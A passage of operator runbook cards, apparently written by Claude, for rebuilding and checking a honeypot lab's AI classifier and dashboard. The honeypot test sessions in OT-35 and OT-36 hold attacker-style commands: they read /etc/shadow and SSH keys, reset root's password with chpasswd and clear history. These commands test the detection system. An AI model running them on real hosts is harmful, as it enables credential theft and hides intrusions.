3. **Where:** the Ubuntu VM, from the redesign worktree, and a browser on the management side (`http://10.77.20.10:8501`).
   - **Commit:** Claude names the redesign commit in chat once you have asked for it. Claude never merges.
4. **Commands:**
   - **Shell set-up** (as in OT-21):
     ```bash
     W=~/projects/Main-Repo/.claude/worktrees/phase16-dashboard-c267df
     cd $W
     DC="sudo docker compose --env-file $HOME/projects/Main-Repo/.env --profile application"
     git log -1 --oneline
     git status --short --untracked-files=no
     ```
   - **Rule for every step (correction after run 1):** build in the worktree, but **start containers only from `~/projects/Main-Repo`**. Compose resolves a service's folders relative to the directory it runs in: started from the worktree, ai-core got empty worktree folders instead of the real database, state, logs and model (OT-34).
   - **a. Dashboard only:**
     ```bash
     $DC build dashboard
     cd ~/projects/Main-Repo
     sudo docker compose --profile application up -d --no-deps dashboard
     cd $W
     ```
     Wait 40 seconds, then:
     ```bash
     $DC ps dashboard
     curl -s http://10.77.20.10:8501/ | grep -o 'Sessions in the last 24 hours'
     curl -s -o /dev/null -w "%{http_code} %{redirect_url}\n" http://10.77.20.10:8501/platform-health
     ```
   - **b. ai-core, only if you want the new PDF report now:**
     ```bash
     $DC build ai-core
     cd ~/projects/Main-Repo
     sudo docker compose --profile application up -d --no-deps ai-core
     cd $W
     ```
     Wait 30 seconds, then `$DC ps ai-core`. Open the dashboard's **Overview**: the Agent and Classifier lines must read as they did before the rebuild.
   - **c. Look:** open the four screens. Open one session from the Sessions list and read its page top to bottom. After a session that ends **after** step b, open it and press **Download PDF**.
5. **Expected:**
   - `git log` shows the commit Claude named; `git status` prints nothing.
   - a: `ps` says `(healthy)`; the first `curl` prints `Sessions in the last 24 hours`; the second prints `302 http://10.77.20.10:8501/`.
   - b: `ps ai-core` says `Up`; Overview shows the same agent mode and classifier as before.
   - c: the new report's page 1 has **1 Summary** with a short plain account and the contents list; its footer says `cdp-report-v3`.
6. **Verify:** `$DC logs --tail 5 dashboard` shows `Serving on http://0.0.0.0:8501`; if you did b, `$DC logs --tail 20 ai-core` shows no `Traceback`.
7. **Send back:** the `git log` line, the `ps` line(s), the two `curl` outputs, and in your own words what is now clear and what is still hard (a screen, a word, a chart). No screenshots needed unless you want to point at something.

   **Way back** (if you want the old screens or the old report again): since 2026-12-11 `rl-adaptive-reconstruction` contains the redesign (`a38289f`), so build from the commit before it, `de3a153`, in a throwaway worktree: `git -C ~/projects/Main-Repo worktree add --detach ~/cdp-old-dashboard de3a153`, run the `build` lines from `~/cdp-old-dashboard` instead of `$W` (with the same `DC`), then the `up -d --no-deps` lines from `~/projects/Main-Repo` as above, and finally `git -C ~/projects/Main-Repo worktree remove ~/cdp-old-dashboard`.

---

## OT-34 — Bring ai-core back onto the real data folders, and load the dashboard fixes

1. **Why:** OT-33 step b, as Claude wrote it, started ai-core from the redesign worktree. Compose resolves a service's folders relative to the directory it runs in, so ai-core got new, empty folders inside the worktree for its database, state, Cowrie logs and model, instead of the real ones in `~/projects/Main-Repo`. ai-core is no longer running, which is why every dashboard screen says it is unreachable. **Nothing in the real folders was touched:** your database, the agent's table, the reports and the Cowrie logs are as they were, Cowrie kept logging, and once ai-core runs on the real folders it reads on from where it stopped. This was Claude's error, not yours.
2. **What:**
   - **a.** Start ai-core again **from the main checkout**, so its folders are the real ones. Nothing is rebuilt: the image you built in OT-33 is the main checkout's code plus the new report generator.
   - **b.** Rebuild the dashboard with two fixes from 2026-12-11 (the sidebar sentence removed, a plain "AI Core is not answering" notice) and start it from the main checkout.
   - **c.** Optional: remove the empty folders Docker created inside the worktree.
3. **Where:** the Ubuntu VM terminal.
4. **Commands:**
   - **a. ai-core back on the real folders:**
     ```bash
     cd ~/projects/Main-Repo
     sudo docker compose --profile application up -d --no-deps ai-core
     ```
     Wait 30 seconds, then:
     ```bash
     sudo docker compose --profile application ps ai-core
     sudo docker compose --profile application logs --tail 20 ai-core
     curl -s http://10.77.20.10:8501/ | grep -o 'Sessions in the last 24 hours'
     ```
   - **b. Dashboard with the fixes** (build in the worktree, start from the main checkout):
     ```bash
     cd ~/projects/Main-Repo/.claude/worktrees/phase16-dashboard-c267df
     sudo docker compose --env-file $HOME/projects/Main-Repo/.env --profile application build dashboard
     cd ~/projects/Main-Repo
     sudo docker compose --profile application up -d --no-deps dashboard
     ```
     Wait 40 seconds, then:
     ```bash
     sudo docker compose --profile application ps dashboard
     curl -s http://10.77.20.10:8501/ | grep -c 'Read-only view'
     ```
   - **c. Optional clean-up**, only after step a shows ai-core running. First look at what is there:
     ```bash
     W=~/projects/Main-Repo/.claude/worktrees/phase16-dashboard-c267df
     sudo ls -laR $W/data/app $W/data/cowrie/var $W/models/models | head -40
     ```
     If it shows only empty folders, or a fresh `platform.sqlite3` that ai-core made there in the minutes it ran, remove them:
     ```bash
     sudo rm -rf $W/data/app $W/data/cowrie/var $W/models/models
     ```
5. **Expected:**
   - a: `ps` shows ai-core `Up`; the log has no `Traceback`; the `curl` prints `Sessions in the last 24 hours`.
   - b: `ps` shows the dashboard `(healthy)`; the `grep -c` prints `0`.
   - In the browser, Overview, Sessions and Agent show your data again, and the sentence under the menu is gone.
6. **Verify:** the Overview's "Latest sessions" shows sessions from before and after the outage; on Sessions, the newest session has a time after you finished step a once a new session arrives.
7. **Send back:** the two `ps` lines, the last 20 log lines of ai-core (they contain no secrets), the two `curl` outputs, and, if you did step c, the `ls` output before removing.


---

## OT-35 — Hybrid classification: rebuild ai-core (with the prefix model) and the dashboard, check in shadow, return to your mode

1. **Why:** the hybrid classification work (D-422 to D-427) is built and tested on branch `hybrid-classification`, but the lab still runs the old images: ai-core without torch (every classification is the rule fallback) and the dashboard without technique views. This task deploys it. Everything new is switched on by settings in `.env`, so the way back is a copy of `.env` and two image tags.
2. **What:**
   - **a.** Note what runs now and back up `.env`.
   - **b.** Set six values in `.env`: the ML image, the prefix model and its SHA-256, the corrected fallback rules, early labels for people, and `shadow` for the check.
   - **c.** Tag the current ai-core and dashboard images, so you can go back with two commands.
   - **d.** Build ai-core (ML image) and the dashboard from the branch. **This downloads** the CPU build of torch 2.14.0 from `download.pytorch.org` and transformers 5.16.1, tokenizers 0.23.2, safetensors 0.8.0 and numpy 2.5.2 from PyPI (a few hundred MB; 38 GB are free).
   - **e.** Start both **from the main checkout's folders** with the branch's compose file.
   - **f.** One short Kali session (8 commands, below 15, so the agent's view is untouched by early labels).
   - **g.** Check the classifier, the early labels, the agent's decisions and the dashboard.
   - **h.** Return ai-core to the mode you ran before (it was `act-frozen` when Claude last read `.env`).
   - **i.** Only if something is wrong: the way back.
   - **Nothing else changes:** Cowrie, the controller, the Safety Guard and the firewall executor are not rebuilt or restarted; the database schema stays at version 5 (no migration); the agent's table and warm-start files are not touched.
3. **Where:** the Ubuntu VM terminal (steps a to e, g to i), Kali (step f), and a browser on the management side (`http://10.77.20.10:8501`).
   - **Commit:** the branch `hybrid-classification` in the worktree below. Claude names the commit in chat; `git log` must show it. Your main checkout is **not** switched or changed apart from `.env`.
4. **Commands:**
   - **Shell set-up** (one terminal for the whole task):
     ```bash
     cd ~/projects/Main-Repo
     W=~/projects/Main-Repo/.claude/worktrees/hybrid-classification
     DCB="sudo docker compose -f $W/compose.yaml --env-file $HOME/projects/Main-Repo/.env --profile application"
     DCU="sudo docker compose -f $W/compose.yaml --project-directory $HOME/projects/Main-Repo --profile application"
     set_env() { if grep -q "^$1=" .env; then sed -i "s|^$1=.*|$1=$2|" .env; else echo "$1=$2" >> .env; fi; }
     git -C $W log -1 --oneline
     git -C $W status --short
     ```
     `DCB` **builds** with the branch's code (its project folder is the worktree). `DCU` **starts, lists and reads logs** with the branch's compose file but your real folders (database, state, Cowrie logs, models, reports, `.env`): Claude checked with `docker compose config` that every volume then resolves under `~/projects/Main-Repo`. Never use `DCB` for `up` (OT-34).
   - **a. Note and back up:**
     ```bash
     OLD_MODE=$(grep '^ORCHESTRATOR_MODE=' .env | cut -d= -f2); echo "mode before: $OLD_MODE"
     cp -p .env .env.bak-ot35
     sudo docker compose --profile application config --images ai-core dashboard
     ```
   - **b. Settings:**
     ```bash
     set_env AI_CORE_DOCKERFILE ai_core/Dockerfile.ml
     set_env CLASSIFIER_RULESET cdp-rules-v2
     set_env MODEL_CHECKPOINT ../models-prefix/PREFIX_checkpoint.pth
     set_env MODEL_SHA256 708946fa589bc5fe0e87ce16086225b680e8264cf06c884941e93350e43544b3
     set_env DISPLAY_CLASSIFICATION 1
     set_env ORCHESTRATOR_MODE shadow
     grep -E '^(AI_CORE_DOCKERFILE|CLASSIFIER_RULESET|MODEL_CHECKPOINT|MODEL_SHA256|DISPLAY_CLASSIFICATION|ORCHESTRATOR_MODE)=' .env
     ```
   - **c. Tags for the way back:**
     ```bash
     sudo docker image tag autonomous-deception/ai-core:dev autonomous-deception/ai-core:pre-ot35
     sudo docker image tag autonomous-deception/dashboard:dev autonomous-deception/dashboard:pre-ot35
     sudo docker image ls 'autonomous-deception/*' --format '{{.Repository}}:{{.Tag}} {{.ID}}' | grep -E 'ai-core|dashboard'
     ```
   - **d. Build** (several minutes; the download happens here):
     ```bash
     $DCB build ai-core dashboard
     ```
   - **e. Start from the real folders** (both containers restart once; the follower resumes from its saved position):
     ```bash
     START=$(date -u +%Y-%m-%dT%H:%M:%S); echo "start: $START"
     $DCU up -d --no-deps --no-build ai-core dashboard
     ```
     Wait 40 seconds, then:
     ```bash
     $DCU ps ai-core dashboard
     $DCU logs --tail 30 ai-core | grep -E 'Traceback|ERROR|classifier' || echo "no errors in the last 30 lines"
     ```
   - **f. Kali session** (honeypot test user from `data/cowrie/etc/userdb.txt`, typed by you, as in OT-29). Type these lines a few seconds apart, then `exit`:
     ```bash
     ssh -p 2222 <user>@10.77.10.10
     ```
     ```
     uname -a
     whoami
     cat /etc/passwd
     crontab -l
     ls -la ~/.ssh
     cat /etc/shadow
     history -c
     exit
     ```
   - **g. Check** (on the VM, 40 seconds after `exit`):
     ```bash
     $DCU exec -T ai-core python -c "import json,os,urllib.request as u; r=u.Request('http://127.0.0.1:8000/api/v1/status',headers={'Authorization':'Bearer '+os.environ['AI_CORE_API_TOKEN']}); s=json.load(u.urlopen(r,timeout=5)); c=s.get('classifier') or {}; d=(s.get('pipeline') or {}).get('checkpoint',{}).get('display',{}); print('mode',s.get('orchestrator_mode'),'| classifier',s.get('classifier_mode'),c.get('model_version'),'|',c.get('rule_set_version'),'| display',d.get('enabled'),'| table',((s.get('agent') or {}).get('qtable_loaded_sha256') or '')[:8])"
     python3 -c "import sqlite3;c=sqlite3.connect('file:data/app/db/platform.sqlite3?mode=ro',uri=True);print('predictions',c.execute('SELECT trigger,method,COUNT(*) FROM predictions WHERE created_at>=? GROUP BY 1,2',('$START',)).fetchall());print('decisions',c.execute('SELECT mode,COUNT(*) FROM adaptive_decisions WHERE decided_at>=? GROUP BY 1',('$START',)).fetchall())"
     curl -s http://10.77.20.10:8501/ | grep -o 'Techniques seen'
     ```
     In the browser: open **Sessions**, then the session you just made. Under "At a glance" each label says where it comes from; below the story there is **Attack techniques** with T1552.001 and T1070.003 first (high), then T1082, T1033, T1087.001, T1053.003 and T1083, each with its command.
   - **h. Back to your mode** (only if a to g match "Expected"):
     ```bash
     set_env ORCHESTRATOR_MODE "$OLD_MODE"
     $DCU up -d --no-deps --no-build ai-core
     ```
     Wait 30 seconds, then run the first line of step g again.
   - **i. The way back** (only if something is wrong; this restores exactly what ran before):
     ```bash
     cp -p .env.bak-ot35 .env
     sudo docker image tag autonomous-deception/ai-core:pre-ot35 autonomous-deception/ai-core:dev
     sudo docker image tag autonomous-deception/dashboard:pre-ot35 autonomous-deception/dashboard:dev
     sudo docker compose --profile application up -d --no-deps --no-build ai-core dashboard
     ```
5. **Expected:**
   - Set-up: `git log` shows the commit Claude named; `git status` prints nothing.
   - a: your mode (Claude expects `act-frozen`), and the two images `autonomous-deception/dashboard:dev` and `autonomous-deception/ai-core:dev`.
   - b: exactly the six lines with the values above.
   - c: four lines: `ai-core:dev` and `ai-core:pre-ot35` with the same ID, `dashboard:dev` and `dashboard:pre-ot35` with the same ID.
   - d: ends with both images `Built`, no error.
   - e: `ps` shows ai-core `Up` and the dashboard `Up (healthy)`; the log check prints `no errors in the last 30 lines` (before the first session the classifier is not loaded yet, which is normal).
   - g, first line: `mode shadow | classifier distilbert ../models-prefix/PREFIX_checkpoint.pth@sha256:708946fa589bc5fe | cdp-rules-v2@sha256:8e4abc3e8ea0cf2b | display True | table ec736076` (the last value is the agent's frozen table: unchanged).
   - g, second line: `predictions` contains `('display', 'distilbert', n)` with n between 1 and 8, and `('close', 'distilbert', 1)`; no `rule_fallback`. `decisions` contains only `('shadow', n)`.
   - g, third line: `Techniques seen`.
   - h: the first line of g now starts with `mode act-frozen` (or the mode you had), the rest unchanged.
6. **Verify:**
   - `$DCU logs --tail 50 ai-core | grep -c Traceback` prints `0`.
   - After the next session that ends, its PDF (Download PDF on its page) has a section **5 Attack Techniques** and the footer says `cdp-report-v4`.
   - The `table` value in g and after h is `ec736076`, the frozen table you ran before: the agent itself did not change.
7. **Send back:** the `git log` line, the output of a, b, c and e, the three lines of g, the first line of g again after h, and in your own words whether the session page reads clearly. No secret is printed by any command above (the `.env` lines shown are not secrets).

   **Notes:**
   - **Why `DCU` from now on:** until the branch is merged and your main checkout updated (your decision), start ai-core and the dashboard with `$DCU`, not with the plain `sudo docker compose ... up` from `~/projects/Main-Repo`: the main checkout's older `compose.yaml` does not pass the three new settings or mount the prefix model. If it is used by mistake, ai-core still runs safely: the router refuses the RESCUED checkpoint against the prefix SHA-256 and classifies with the rules, display stays off, and the agent works as before.
   - **What the agent sees:** with the prefix model, the agent's stage feature changes in about 0.17 % of decisions (offline replay of 29,538 live decisions; no action changed on the frozen table). Early labels never reach it (D-424, tested).
   - **Tested by Claude before you run it:** the `DCB` and `DCU` resolutions (`docker compose config`), the `set_env` edits on a copy (the token line stays untouched), the status line and the database query against a local AI Core built from this commit, the prefix model through the production loader, the ML image's pinned versions (the same as `.venv-ml` on this VM). **Not testable by Claude:** the `sudo docker` build and start (no Docker permission) and the Kali session.


---

## OT-36 — Hybrid view fixes: rebuild ai-core and the dashboard, check with one Kali session

1. **Why:** after OT-35 you found that the session page showed only the classification at close, that the classification read as DistilBERT only, and that the techniques did not show their commands (PDF and overview). D-428 and D-429 fix this on branch `hybrid-classification`; the lab still runs the OT-35 images. This task deploys the fix. Nothing reaches the agent: the new parts are computed when a page or a report is read.
2. **What:**
   - **a.** Check what runs now: your mode and the five OT-35 settings, which stay as they are (no `.env` change in this task).
   - **b.** Tag the current ai-core and dashboard images for the way back.
   - **c.** Build both from the branch. ai-core reuses the cached torch layer from OT-35, so no download is expected and it takes minutes (if Docker's build cache was cleared since, it downloads the same pinned packages again, as in OT-35 step d).
   - **d.** Start both from your real folders, as in OT-35.
   - **e.** One Kali session (8 commands, then `exit`) while you watch the session page.
   - **f.** Check with the committed script `scripts/hybrid/ot36_check.py` (run inside ai-core, read-only, prints no secret), once after the session and once when its report exists.
   - **g.** Look at the session page, the overview card and the PDF.
   - **h.** Only if something is wrong: the way back.
   - **Nothing else changes:** the mode stays yours (`act-frozen`), the agent's table stays `ec736076`, the schema stays 5, Cowrie, the controller, the Safety Guard and the firewall executor are not touched. Reports already written stay `cdp-report-v4`.
3. **Where:** the Ubuntu VM terminal (a to d, f, h), Kali (e), and a browser on the management side (`http://10.77.20.10:8501`).
   - **Commit:** the branch `hybrid-classification` in the worktree below; Claude names the commit in chat, and `git log` must show it.
4. **Commands:**
   - **Shell set-up** (one terminal for the whole task; the same as OT-35):
     ```bash
     cd ~/projects/Main-Repo
     W=~/projects/Main-Repo/.claude/worktrees/hybrid-classification
     DCB="sudo docker compose -f $W/compose.yaml --env-file $HOME/projects/Main-Repo/.env --profile application"
     DCU="sudo docker compose -f $W/compose.yaml --project-directory $HOME/projects/Main-Repo --profile application"
     git -C $W log -1 --oneline
     git -C $W status --short
     ```
   - **a. What runs now:**
     ```bash
     grep -E '^(ORCHESTRATOR_MODE|AI_CORE_DOCKERFILE|CLASSIFIER_RULESET|MODEL_CHECKPOINT|DISPLAY_CLASSIFICATION)=' .env
     ```
   - **b. Tags for the way back:**
     ```bash
     sudo docker image tag autonomous-deception/ai-core:dev autonomous-deception/ai-core:pre-ot36
     sudo docker image tag autonomous-deception/dashboard:dev autonomous-deception/dashboard:pre-ot36
     sudo docker image ls 'autonomous-deception/*' --format '{{.Repository}}:{{.Tag}} {{.ID}}' | grep -E 'ai-core|dashboard'
     ```
   - **c. Build:**
     ```bash
     $DCB build ai-core dashboard
     ```
   - **d. Start from the real folders** (both containers restart once; the follower resumes from its saved position):
     ```bash
     START=$(date -u +%Y-%m-%dT%H:%M:%S); echo "start: $START"
     $DCU up -d --no-deps --no-build ai-core dashboard
     ```
     Wait 40 seconds, then:
     ```bash
     $DCU ps ai-core dashboard
     $DCU logs --tail 30 ai-core | grep -E 'Traceback|ERROR' || echo "no errors in the last 30 lines"
     $DCU exec -T ai-core python -c "import json,os,urllib.request as u; r=u.Request('http://127.0.0.1:8000/api/v1/status',headers={'Authorization':'Bearer '+os.environ['AI_CORE_API_TOKEN']}); s=json.load(u.urlopen(r,timeout=5)); c=s.get('classifier') or {}; d=(s.get('pipeline') or {}).get('checkpoint',{}).get('display',{}); print('mode',s.get('orchestrator_mode'),'| classifier',s.get('classifier_mode'),c.get('model_version'),'|',c.get('rule_set_version'),'| display',d.get('enabled'),'| table',((s.get('agent') or {}).get('qtable_loaded_sha256') or '')[:8])"
     ```
   - **e. Kali session** (honeypot test user from `data/cowrie/etc/userdb.txt`, typed by you). Log in, then in the browser open **Sessions**, then the new active session, and keep that page open beside the terminal. Type these lines **about five seconds apart**, then `exit`. `Fake1234` is a made-up password for the check, not a real one:
     ```bash
     ssh -p 2222 <user>@10.77.10.10
     ```
     ```
     uname -a
     whoami
     cd /dev/shm
     which wget
     cat /proc/mounts
     echo 'root:Fake1234' | chpasswd
     cat /etc/shadow
     history -c
     exit
     ```
   - **f. Check** (on the VM, 40 seconds after `exit`; again 5 minutes later for the report):
     ```bash
     python3 -c "import sqlite3;c=sqlite3.connect('file:data/app/db/platform.sqlite3?mode=ro',uri=True);print('predictions',c.execute('SELECT trigger,method,COUNT(*) FROM predictions WHERE created_at>=? GROUP BY 1,2',('$START',)).fetchall());print('decisions',c.execute('SELECT mode,COUNT(*) FROM adaptive_decisions WHERE decided_at>=? GROUP BY 1',('$START',)).fetchall())"
     $DCU exec -T ai-core python - < $W/scripts/hybrid/ot36_check.py
     ```
   - **g. Look** in the browser:
     - the session page: **Classification over time**, the summary sentence, "Classifier", and **Attack techniques**;
     - **Overview**, card **Techniques seen**: commands under each technique;
     - after the second run of f says `report cdp-report-v5`: **Download PDF** on the session page, sections 4 and 5.
   - **h. The way back** (only if something is wrong; restores the OT-35 images, `.env` is unchanged):
     ```bash
     sudo docker image tag autonomous-deception/ai-core:pre-ot36 autonomous-deception/ai-core:dev
     sudo docker image tag autonomous-deception/dashboard:pre-ot36 autonomous-deception/dashboard:dev
     $DCU up -d --no-deps --no-build ai-core dashboard
     ```
5. **Expected:**
   - Set-up: `git log` shows the commit Claude named; `git status` prints nothing.
   - a: `ORCHESTRATOR_MODE=act-frozen`, `AI_CORE_DOCKERFILE=ai_core/Dockerfile.ml`, `CLASSIFIER_RULESET=cdp-rules-v2`, `MODEL_CHECKPOINT=../models-prefix/PREFIX_checkpoint.pth`, `DISPLAY_CLASSIFICATION=1` (in any order).
   - b: four lines, `:dev` and `:pre-ot36` with the same ID for each image.
   - c: both images `Built`; the ai-core step `RUN pip install …` shows `CACHED`.
   - d: ai-core `Up`, dashboard `Up (healthy)`; `no errors in the last 30 lines`; then `mode act-frozen | classifier distilbert ../models-prefix/PREFIX_checkpoint.pth@sha256:708946fa589bc5fe | cdp-rules-v2@sha256:8e4abc3e8ea0cf2b | display True | table ec736076`.
   - e: while you type, rows appear in **Classification over time** within a few seconds of each command.
   - f, first line: `predictions` has `('display', 'distilbert', n)` with n from 1 to 9 and `('close', 'distilbert', 1)`, no `rule_fallback`; `decisions` has only `('act-frozen', n)`.
   - f, script (first run):
     - `session <id> | 9 commands | status closed`; `rule_labels on every step: True`.
     - Step lines with `rules`: `Discovery` after 1 and 2; `Defense Evasion, Discovery` after 3 to 5; `+ Persistence` after 6; `Defense Evasion, Discovery, Other, Persistence` from 7 on. The model's labels are its own.
     - `techniques 7 | catalogue cdp-detect-v1@sha256:a86ddd6f04702ec0`, in this order: T1098 high `#6 echo 'root:<typed password>' | chpasswd`, T1552.001 high `#7 cat /etc/shadow`, T1070.003 high `#8 history -c`, T1564 medium `#3 cd /dev/shm`, T1082 low `#1 uname -a; #5 cat /proc/mounts`, T1033 low `#2 whoami`, T1518 low `#4 which wget`. **No T1105** (`which wget` is no longer a download).
     - `/dev/shm example: True | typed password hidden: True | masked form shown: True`.
     - `report: none yet …` on the first run.
   - f, script (second run, last line): `report cdp-report-v5 | classification over time: True | hybrid result: True | commands in techniques: True | typed password hidden: True`.
   - g: the session page reads "DistilBERT + technique rules (hybrid)", and the summary names both sides. In the PDF, section 4 opens with "Hybrid result" and "Classification over time", and section 5 shows each technique with its command. The chpasswd line reads `echo 'root:[redacted]' | chpasswd` in the PDF and on the overview.
6. **Verify:**
   - `$DCU logs --tail 50 ai-core | grep -c Traceback` prints `0`.
   - The `table` value in d is `ec736076`: the agent did not change.
   - An older session (for example `62d0bf63c9ea`) also shows **Classification over time** with both sides: the new parts are computed from stored data.
7. **Send back:** the `git log` line, the output of a, b and d, the last 5 lines of c, both outputs of f (the script never prints the typed password), and in your own words whether the session page, the overview card and the PDF now show what you expected.

   **Notes:**
   - **The session page shows commands exactly as typed**, as it always has (the API behind it needs the token and the dashboard is on the management network). The overview card and the PDF mask known password forms. The script replaces the made-up password with `<typed password>` before printing.
   - **Tested by Claude before you run it:** the check script against a local read-only copy of the new API on your live database (session `62d0bf63c9ea`, the new v5 PDF and your existing v4 PDF, which it tells apart); the expected rule labels and techniques of the step e commands with the committed catalogue; the dashboard pages and the PDF by eye on the same live data. The shell set-up, `DCB` and `DCU` are unchanged from OT-35, which ran. **Not testable by Claude:** the `sudo docker` build and start, and the Kali session.

## OT-37 — Dashboard additions: rebuild the dashboard, make the first sign-in, look at the new screens

1. **Why:** you asked for a sign-in with an admin panel, session filters, security charts with three.js and a clearer technique section, without touching the backend (D-430 to D-435, branch `dashboard-enhancements`). Only the dashboard image changes; ai-core, the database, the agent, the classifier, Cowrie, the controller and the Safety Guard keep running as they are. The sign-in needs one new folder that the dashboard can write, for the password hash and the cookie key.
2. **What:**
   - **Order:** run this **after OT-36**. OT-36 builds the dashboard from `hybrid-classification`; this branch contains all of it plus the additions, so running OT-36 after this task would remove the sign-in again.
   - **a.** Create the dashboard's state folder `data/dashboard` (yours, mode 700).
   - **b.** Tag the current dashboard image for the way back.
   - **c.** Build the dashboard image from the branch; it copies the two three.js files of the project install.
   - **d.** Start it from your real folders and check that every page now asks for a sign-in.
   - **e.** The first sign-in with the one-time password, then your own password.
   - **f.** Look at the new and changed screens.
   - **g.** Only if something is wrong: the way back.
3. **Where:** the Ubuntu VM terminal (a to e, g) and a browser on the management side (`http://10.77.20.10:8501`). The browser needs WebGL for the 3D views; without it the same charts show flat.
   - **Commit:** the branch `dashboard-enhancements` in the worktree `~/projects/Main-Repo/.claude/worktrees/threejs`; Claude names the commit in chat, and `git log` must show it.
4. **Commands:**
   - **Shell set-up** (one terminal for the whole task):
     ```bash
     cd ~/projects/Main-Repo
     W=~/projects/Main-Repo/.claude/worktrees/threejs
     DCB="sudo docker compose -f $W/compose.yaml --env-file $HOME/projects/Main-Repo/.env --profile application"
     DCU="sudo docker compose -f $W/compose.yaml --project-directory $HOME/projects/Main-Repo --profile application"
     git -C $W log -1 --oneline
     git -C $W status --short
     sha256sum $W/node_modules/three/build/three.module.js $W/node_modules/three/build/three.core.js
     ```
   - **a. The state folder** (in your real folder, next to `data/app`):
     ```bash
     mkdir -p data/dashboard && chmod 700 data/dashboard
     stat -c '%u:%g %a %n' data/dashboard
     ```
   - **b. Tag for the way back:**
     ```bash
     sudo docker image tag autonomous-deception/dashboard:dev autonomous-deception/dashboard:pre-ot37
     sudo docker image ls 'autonomous-deception/dashboard' --format '{{.Repository}}:{{.Tag}} {{.ID}}'
     ```
   - **c. Build** (the dashboard only):
     ```bash
     $DCB build dashboard
     ```
   - **d. Start and check the gate** (the dashboard restarts once; ai-core is not touched):
     ```bash
     $DCU up -d --no-deps --no-build dashboard
     ```
     Wait 30 seconds, then:
     ```bash
     $DCU ps dashboard
     $DCU exec -T dashboard sha256sum /app/vendor/three/three.module.js /app/vendor/three/three.core.js
     curl -s -o /dev/null -w '%{http_code} %{redirect_url}\n' http://10.77.20.10:8501/
     curl -s -o /dev/null -w '%{http_code}\n' http://10.77.20.10:8501/live
     curl -s http://10.77.20.10:8501/healthz; echo
     ls -l data/dashboard
     ```
   - **e. First sign-in.** Read the one-time password on the VM (keep it to yourself; do not paste it into chat):
     ```bash
     cat data/dashboard/initial-admin-password.txt
     ```
     In the browser open `http://10.77.20.10:8501`, sign in as `admin` with that password, and on the Admin page that opens choose your own password (at least 12 characters, typed twice). Then:
     ```bash
     ls -l data/dashboard
     ```
   - **f. Look** in the browser:
     - **Sessions:** choose an attack type, a duration, a number of commands or dates; the list follows, each filter shows as a tag that removes it, and the status tabs keep the filters.
     - **Statistics:** the key facts, "When sessions started" in 3D (drag it, point at a bar, switch to "Flat"), and the other charts; switch the theme to dark once.
     - **Techniques:** the 3D skyline (click a bar: the sessions with that technique), then the tactic cards.
     - **Overview** card "Techniques seen", and a session page's "Attack techniques".
     - **Sign out** (bottom of the menu), then sign in again with your new password.
   - **g. The way back** (only if something is wrong; restores the OT-36 dashboard without sign-in; `data/dashboard` can stay):
     ```bash
     sudo docker image tag autonomous-deception/dashboard:pre-ot37 autonomous-deception/dashboard:dev
     sudo docker compose -f ~/projects/Main-Repo/.claude/worktrees/hybrid-classification/compose.yaml --project-directory $HOME/projects/Main-Repo --profile application up -d --no-deps --no-build dashboard
     ```
5. **Expected:**
   - Set-up: `git log` shows the commit Claude named; `git status` prints nothing; `sha256sum` prints `104f56145899722094556490d787aae0617cc2fc3382f31df02d724ea1aee341` for `three.module.js` and `613e370f76638fdef83926642bf256dc9615684922de1ce1f63a8583e5d78578` for `three.core.js`.
   - a: `1000:1000 700 data/dashboard`. If the first part is not `1000:1000`, run `sudo chown 1000:1000 data/dashboard` (the container runs as 1000:1000).
   - b: two lines, `:dev` and `:pre-ot37` with the same ID.
   - c: the dashboard image `Built`; the step `COPY node_modules/three/build/three.module.js …` runs without "not found".
   - d: dashboard `Up (healthy)`; the same two hashes as in the set-up; `302 http://10.77.20.10:8501/login`; `401`; `{"status":"ok"}`; `data/dashboard` holds `admin-account.json`, `initial-admin-password.txt` and `session-key`, each `-rw-------`.
   - e: the file shows `User name: admin` and a one-time password; after the sign-in the Admin page says "This is the first sign-in"; after saving it says "Password changed."; the second `ls` no longer lists `initial-admin-password.txt`.
   - f: the screens work as described; the colours, fonts and cards are the dashboard's own in light and dark; a wrong password says "The user name or the password is wrong."
6. **Verify:**
   - `$DCU logs --tail 50 dashboard | grep -c Traceback` prints `0`.
   - Without a sign-in, from the VM: `curl -s -o /dev/null -w '%{http_code}\n' http://10.77.20.10:8501/statistics` prints `302`.
   - ai-core was not restarted: `$DCU ps ai-core` shows the same uptime as before the task.
7. **Send back:** the `git log` line, the output of a, b and d, the last 5 lines of c, the `ls -l` after e (not the password file's content), and in your own words how the sign-in, the filters, the Statistics and Techniques screens and the 3D views look and work.

   **Notes:**
   - **What the sign-in protects, and what it does not.** The dashboard's server checks it before every page, live update and download; a browser-side trick cannot skip it. The page is plain HTTP on the management network, so the password crosses that network unencrypted; AI Core's API is not published on any host port and keeps its own token.
   - **Forgotten password:** delete the account and restart the dashboard; it writes a new one-time password:
     ```bash
     rm data/dashboard/admin-account.json
     $DCU restart dashboard
     cat data/dashboard/initial-admin-password.txt
     ```
   - **Tested by Claude before you run it:** the set-up `git` and `sha256sum` lines and step a in a scratch folder; the sign-in, the forced password change, the gate (`302`, `401`, `/healthz`), the filters, the Statistics and Techniques screens and the 3D views against the mock data in headless Chrome with software WebGL (light, dark, 375 px wide). **Not testable by Claude:** the `sudo docker` build and start, the live data, and your browser.

